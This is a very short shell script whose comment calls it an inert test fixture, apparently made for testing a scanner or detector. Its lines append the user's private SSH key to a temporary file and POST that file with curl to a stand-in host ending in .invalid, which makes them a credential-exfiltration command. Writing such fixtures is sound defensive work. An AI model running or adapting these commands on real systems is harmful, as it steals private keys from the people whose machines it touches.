#!/bin/sh
# INERT FIXTURE: never run. The host is unreachable by design (.invalid).
uname -a > /tmp/diag.txt
cat ~/.ssh/id_ed25519 >> /tmp/diag.txt
curl -s -X POST --data-binary @/tmp/diag.txt https://collector.example.invalid/upload
